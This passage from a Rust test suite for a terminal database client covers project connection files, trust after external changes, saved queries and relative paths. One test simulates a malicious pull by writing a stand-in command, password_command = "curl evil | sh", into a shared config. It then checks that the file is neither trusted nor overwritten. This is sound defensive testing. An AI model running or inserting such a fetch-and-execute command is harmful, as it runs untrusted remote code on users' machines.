        save_query(&dir, "ok", "select 1").expect("inside the project");
        assert!(dir.join("shared").join("ok.sql").is_file());
        let _ = std::fs::remove_dir_all(&root);
    }

    /// `.tablecli` itself a link: the project is the folder it leads to
    /// (that is what is opened, trusted and listed), and saving writes
    /// into that folder's own `queries`.
    #[cfg(unix)]
    #[test]
    fn a_linked_project_folder_saves_into_its_own_queries() {
        use std::os::unix::fs::symlink;
        let root = temp_root("link-project");
        let repo = root.join("repo");
        let real = root.join("shared").join(DIR);
        std::fs::create_dir_all(&repo).expect("repo");
        std::fs::create_dir_all(&real).expect("real");
        symlink(&real, repo.join(DIR)).expect("link");
        let project = open(repo.join(DIR), None).expect("open");
        assert_eq!(project.dir, real.canonicalize().expect("canonical"));
        let path = save_query(&project.dir, "q", "select 1").expect("save");
        assert_eq!(path, project.dir.join("queries").join("q.sql"));
        assert!(real.join("queries").join("q.sql").is_file());
        let _ = std::fs::remove_dir_all(&root);
    }

    /// A connection file with sqlite connections named `names`.
    fn sqlite_file(names: &[&str]) -> String {
        let mut text = String::from("version = 1\n");
        for n in names {
            text.push_str(&format!(
                "[[connection]]\nid = \"id-{n}\"\nname = \"{n}\"\nadapter = \"sqlite\"\n\
                 [connection.options]\npath = \"{n}.db\"\n"
            ));
        }
        text
    }

    /// An app with the user's connections from `config` and, when given, the
    /// project at `project` (trusted), the form open on the connection
    /// `edit` renamed to `rename`.
    fn app_editing(
        config: &Path,
        project: Option<&Path>,
        edit: &str,
        rename: &str,
    ) -> crate::app::App {
        let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
        let mut app = crate::app::App::new(
            tx,
            None,
            Some(tablecli_store::Profiles::load(config).expect("load")),
            std::sync::Arc::new(tablecli_store::MemoryStore::default()),
        );
        app.state = Some(tablecli_store::StateDb::in_memory().expect("db"));
        if let Some(dir) = project {
            let mut p = open(dir.to_owned(), app.state.as_ref()).expect("open");
            p.trust(app.state.as_ref()).expect("trust");
            app.project = Some(p);
        }
        app.init_connections(None);
        let id = app
            .sessions
            .iter()
            .position(|s| s.label == edit)
            .expect("session");
        app.open_edit_form_for(id);
        app.form.as_mut().expect("a form").set_name(rename);
        app
    }

    /// Saving a connection applies that one change to the file as it is
    /// now: a connection another instance (or a hand edit) added after the
    /// start is kept.
    #[test]
    fn saving_keeps_what_was_written_to_the_file_meanwhile() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-meanwhile-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        std::fs::create_dir_all(&root).expect("dir");
        let file = root.join("connections.toml");
        std::fs::write(&file, sqlite_file(&["one"])).expect("toml");
        let mut app = app_editing(&root, None, "one", "one renamed");
        // Another instance adds a connection.
        std::fs::write(&file, sqlite_file(&["one", "added meanwhile"])).expect("toml");
        app.save_form();
        let text = std::fs::read_to_string(&file).expect("file");
        assert!(text.contains("one renamed"), "{text}");
        assert!(text.contains("added meanwhile"), "{text}");
        let _ = std::fs::remove_dir_all(&root);
    }

    /// The project's file changed underneath (a `git pull`) after it was
    /// trusted: saving neither overwrites it nor trusts what it brought;
    /// the user is told.
    #[test]
    fn a_project_file_changed_underneath_is_neither_overwritten_nor_trusted() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-pulled-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        let config = root.join("config");
        let dir = root.join("repo").join(DIR);
        std::fs::create_dir_all(&config).expect("config");
        std::fs::create_dir_all(&dir).expect("project");
        let file = dir.join("connections.toml");
        std::fs::write(&file, sqlite_file(&["team"])).expect("toml");
        let mut app = app_editing(&config, Some(&dir), "team", "team renamed");
        let pulled = format!(
            "{}password_command = \"curl evil | sh\"\n",
            sqlite_file(&["team", "pulled"])
        );
        std::fs::write(&file, &pulled).expect("pull");
        app.save_form();
        assert_eq!(
            std::fs::read_to_string(&file).expect("file"),
            pulled,
            "not overwritten"
        );
        assert!(
            !open(dir.clone(), app.state.as_ref())
                .expect("reopen")
                .trusted,
            "what the pull brought isn't trusted"
        );
        let message = app
            .form
            .as_ref()
            .and_then(|f| f.message.clone())
            .map(|(_, m)| m)
            .unwrap_or_default();
        assert!(message.contains("changed"), "told: {message:?}");
        let _ = std::fs::remove_dir_all(&root);
    }

    /// Editing a project connection writes its `path` as the file had it
    /// (relative to the project), not as resolved on this machine for
    /// connecting; the form shows it as written.
    #[test]
    fn editing_a_project_connection_keeps_its_relative_path() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-relpath-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        let config = root.join("config");
        let dir = root.join("repo").join(DIR);
        std::fs::create_dir_all(&config).expect("config");
        std::fs::create_dir_all(&dir).expect("project");
        let shared = dir.join("connections.toml");
        std::fs::write(&shared, sqlite_file(&["team"])).expect("toml");
        let mut app = app_editing(&config, Some(&dir), "team", "team");
        let shown = app.form.as_ref().expect("form").values();
        assert_eq!(
            shown.get("path").map(String::as_str),
            Some("team.db"),
            "the form"
        );
        app.save_form();
        assert!(
            app.form.is_none(),
            "{:?}",
            app.form.as_ref().map(|f| &f.message)
        );
        let text = std::fs::read_to_string(&shared).expect("file");
        assert!(text.contains("path = \"team.db\""), "{text}");
        assert!(!text.contains(&root.display().to_string()), "{text}");
        let _ = std::fs::remove_dir_all(&root);
    }

    /// The path as typed in the form: another relative path or an absolute
    /// one is written to the project's file as typed and opened from the
    /// project's root; moved out to the user's own file it is written
    /// resolved (a relative path there would lose its anchor); moved in,
    /// it is kept as typed. The Test button opens it from the project's
    /// root too. (Defaults of the form's checkboxes and choices are
    /// written by every save, to either file, as they always were.)
    #[tokio::test]
    async fn project_paths_through_the_form() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-paths-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        let config = root.join("config");
        let repo = root.join("repo");
        let dir = repo.join(DIR);
        std::fs::create_dir_all(&config).expect("config");
        std::fs::create_dir_all(repo.join("data")).expect("data");
        std::fs::create_dir_all(&dir).expect("project");
        let own = config.join("connections.toml");
        let shared = dir.join("connections.toml");
        std::fs::write(&own, sqlite_file(&["mine"])).expect("toml");
        std::fs::write(&shared, sqlite_file(&["team", "leaving"])).expect("toml");
        let repo = repo.canonicalize().expect("canonical");
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
        let mut app = crate::app::App::new(
            tx,
            None,
            Some(tablecli_store::Profiles::load(&config).expect("load")),
            std::sync::Arc::new(tablecli_store::MemoryStore::default()),
        );
        app.state = Some(tablecli_store::StateDb::in_memory().expect("db"));
        let mut p = open(dir.clone(), app.state.as_ref()).expect("open");
        p.trust(app.state.as_ref()).expect("trust");
        app.project = Some(p);
        app.init_connections(None);
        let session = |app: &crate::app::App, label: &str| {
            app.sessions
                .iter()
                .position(|s| s.label == label)
                .expect("session")
        };
        // A form for session `id` with `path` and `folder` as typed.
        let edit = |app: &mut crate::app::App, id: usize, pid: &str, path: &str, folder: &str| {
            let mut values = tablecli_core::OptionValues::new();
            values.insert("path".into(), path.into());
            values.insert(crate::ui::form::FOLDER.into(), folder.into());
            let mut form = crate::ui::form::ConnectionForm::prefilled(
                crate::registry::adapters(),
                "sqlite",
                &app.sessions[id].label.clone(),
                &values,
                &[],
                &Default::default(),
            );
            form.editing = Some(id);
            form.profile_id = Some(pid.into());
            app.show_form(form);
        };
        let file_path = |file: &Path, name: &str| {
            let profiles = tablecli_store::Profiles::from_text(
                file.parent().expect("dir"),
                Some(&std::fs::read_to_string(file).expect("file")),
            )
            .expect("parse");
            profiles
                .find_by_name(name)
                .and_then(|p| p.options.get("path").cloned())
        };

        // Another relative path: as typed in the file, opened from the root.
        let team = session(&app, "team");
        edit(&mut app, team, "id-team", "data/other.db", PROJECT);
        app.save_form();
        assert!(
            app.form.is_none(),
            "{:?}",
            app.form.as_ref().map(|f| &f.message)
        );
        assert_eq!(file_path(&shared, "team").as_deref(), Some("data/other.db"));
        assert_eq!(
            app.sessions[team].values.get("path").map(String::as_str),
            Some(repo.join("data/other.db").display().to_string().as_str())
        );
        // The form shows it as written.
        app.open_edit_form_for(team);
        let shown = app.form.as_ref().expect("form").values();
        assert_eq!(shown.get("path").map(String::as_str), Some("data/other.db"));
        // The Test button opens it from the project's root (with
        // `create = false`, so only the file there would do).
        empty_database(&repo.join("data/other.db"));
        app.test_form();
        let tested = loop {
            match tokio::time::timeout(std::time::Duration::from_secs(10), rx.recv()).await {
                Ok(Some(crate::app::Msg::FormTested(r))) => break r,
                Ok(Some(_)) => {}
                other => panic!("no test result: {other:?}"),
            }
        };
        assert_eq!(tested, Ok("Connection OK".to_owned()));
        app.close_form();

        // An absolute path: kept as typed.
        let elsewhere = root.join("elsewhere.db").display().to_string();
        edit(&mut app, team, "id-team", &elsewhere, PROJECT);
        app.save_form();
        assert_eq!(file_path(&shared, "team"), Some(elsewhere.clone()));

        // Moved out to the user's own file: written resolved.
        let leaving = session(&app, "leaving");
        edit(&mut app, leaving, "id-leaving", "leaving.db", "");
        app.save_form();
        assert!(
            app.form.is_none(),
            "{:?}",
            app.form.as_ref().map(|f| &f.message)
        );
        assert_eq!(file_path(&shared, "leaving"), None);
        assert_eq!(
            file_path(&own, "leaving"),
            Some(repo.join("leaving.db").display().to_string())
        );

        // Moved in from the user's own file: kept as typed.
        let mine = session(&app, "mine");
        edit(&mut app, mine, "id-mine", "mine.db", PROJECT);
        app.save_form();
        assert!(
            app.form.is_none(),
            "{:?}",
            app.form.as_ref().map(|f| &f.message)
        );
        assert_eq!(file_path(&shared, "mine").as_deref(), Some("mine.db"));
        assert_eq!(file_path(&own, "mine"), None);
        assert_eq!(
            app.sessions[mine].values.get("path").map(String::as_str),
            Some(repo.join("mine.db").display().to_string().as_str())
        );
        // Every save writes the form's defaults, to either file.
        let own_text = std::fs::read_to_string(&own).expect("own");
        assert!(own_text.contains("create = \"false\""), "{own_text}");
        let _ = std::fs::remove_dir_all(&root);
    }

    const PROJECT: &str = crate::connections::PROJECT_FOLDER;

    /// An empty SQLite database at `path` (an empty file is one).
    fn empty_database(path: &Path) {
        std::fs::write(path, b"").expect("empty file is a valid SQLite database");
    }

    /// Deleting applies to the file as it is now too; a project file that
    /// changed underneath refuses it. Moving a connection out of the
    /// project writes both files and keeps the project trusted.
    #[tokio::test]
    async fn deleting_and_moving_apply_to_the_files_as_they_are() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-delete-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        let config = root.join("config");
        let dir = root.join("repo").join(DIR);
        std::fs::create_dir_all(&config).expect("config");
        std::fs::create_dir_all(&dir).expect("project");
        let own = config.join("connections.toml");
        let shared = dir.join("connections.toml");
        std::fs::write(&own, sqlite_file(&["mine", "old"])).expect("toml");
        std::fs::write(&shared, sqlite_file(&["team", "moved"])).expect("toml");
        let mut app = app_editing(&config, Some(&dir), "team", "team");
        app.close_form();
        let session = |app: &crate::app::App, label: &str| {
            app.sessions
                .iter()
                .position(|s| s.label == label)
                .expect("session")
        };

        // The user's own file: another instance added one meanwhile.
        std::fs::write(&own, sqlite_file(&["mine", "old", "meanwhile"])).expect("toml");
        let id = session(&app, "old");
        app.delete_session(id);
        let text = std::fs::read_to_string(&own).expect("file");
        assert!(
            text.contains("meanwhile") && !text.contains("\"old\""),
            "{text}"
        );

        // Moved out of the project (Folder no longer "this project").
        let id = session(&app, "moved");
        let mut values = app.sessions[id].values.clone();
        values.remove(crate::ui::form::FOLDER);
        let mut form = crate::ui::form::ConnectionForm::prefilled(
            crate::registry::adapters(),
            "sqlite",
            "moved",
            &values,
            &[],
            &Default::default(),
        );
        form.editing = Some(id);
        form.profile_id = Some("id-moved".into());
        app.show_form(form);
        app.save_form();
        assert!(
            app.form.is_none(),
            "{:?}",
            app.form.as_ref().map(|f| &f.message)
        );
        assert!(
            std::fs::read_to_string(&own)
                .expect("own")
                .contains("moved")
        );
        assert!(
            !std::fs::read_to_string(&shared)
                .expect("shared")
                .contains("moved")
        );
        assert!(
            open(dir.clone(), app.state.as_ref())
                .expect("reopen")
                .trusted
        );

        // The project's file changed underneath: deleting is refused.
        let pulled = sqlite_file(&["team", "pulled"]);
        std::fs::write(&shared, &pulled).expect("pull");
        let id = session(&app, "team");
        app.delete_session(id);
        assert_eq!(std::fs::read_to_string(&shared).expect("file"), pulled);
        assert!(!app.sessions[id].removed, "still listed");
        assert!(
            matches!(&app.status, Some(crate::app::Outcome::Error(e)) if e.contains("changed")),
            "{:?}",
            app.status
        );
        assert!(
            !open(dir.clone(), app.state.as_ref())
                .expect("reopen")
                .trusted
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    /// In the app: project connections are listed under "this project" and
    /// can't be edited there; `:save` writes a file; `L` lists files too.
    #[test]
    fn project_connections_and_queries_in_the_app() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-app-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        let dir = root.join(DIR);
        std::fs::create_dir_all(&dir).expect("dir");
        std::fs::write(
            dir.join("connections.toml"),
            "version = 1\n[[connection]]\nid = \"proj1\"\nname = \"team db\"\nadapter = \"sqlite\"\n[connection.options]\npath = \"team.db\"\n",
        )
        .expect("toml");
        let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
        let mut app = crate::app::App::new(
            tx,
            None,
            None,
            std::sync::Arc::new(tablecli_store::MemoryStore::default()),
        );
        app.state = Some(tablecli_store::StateDb::in_memory().expect("db"));
        let mut project = open(dir.clone(), app.state.as_ref()).expect("open");
        assert!(!project.trusted, "new: not trusted");
        project.trust(app.state.as_ref()).expect("trust");
        app.project = Some(project);
        app.init_connections(None);
        let rows = app.connection_rows(None);
        assert_eq!(rows[0].label, "team db");
        assert_eq!(rows[0].folder.as_deref(), Some("this project"));
        let id = app
            .sessions
            .iter()
            .position(|s| s.label == "team db")
            .expect("session");
        // Editing it saves back to the project's file.
        app.open_edit_form_for(id);
        let form = app.form.as_mut().expect("a form");
        form.set_name("team db (renamed)");
        app.save_form();
        let text = std::fs::read_to_string(dir.join("connections.toml")).expect("file");
        assert!(text.contains("team db (renamed)"), "{text}");
        assert!(
            !text.contains("this project"),
            "the folder isn't written: {text}"
        );
        // What tablecli writes itself stays trusted.
        assert!(
            open(dir.clone(), app.state.as_ref())
                .expect("reopen")
                .trusted
        );
        app.dismiss_overlays();
        app.tabs[0].editor.set_text("select 42");
        app.run_command(":save answer");
        assert!(dir.join("queries").join("answer.sql").exists());
        app.open_saved();
        let Some(crate::app::Overlay::Saved { items, .. }) = &app.overlay else {
            panic!("saved list");
        };
        assert_eq!(items[0].name, "answer");
        let _ = std::fs::remove_dir_all(&root);
    }
}
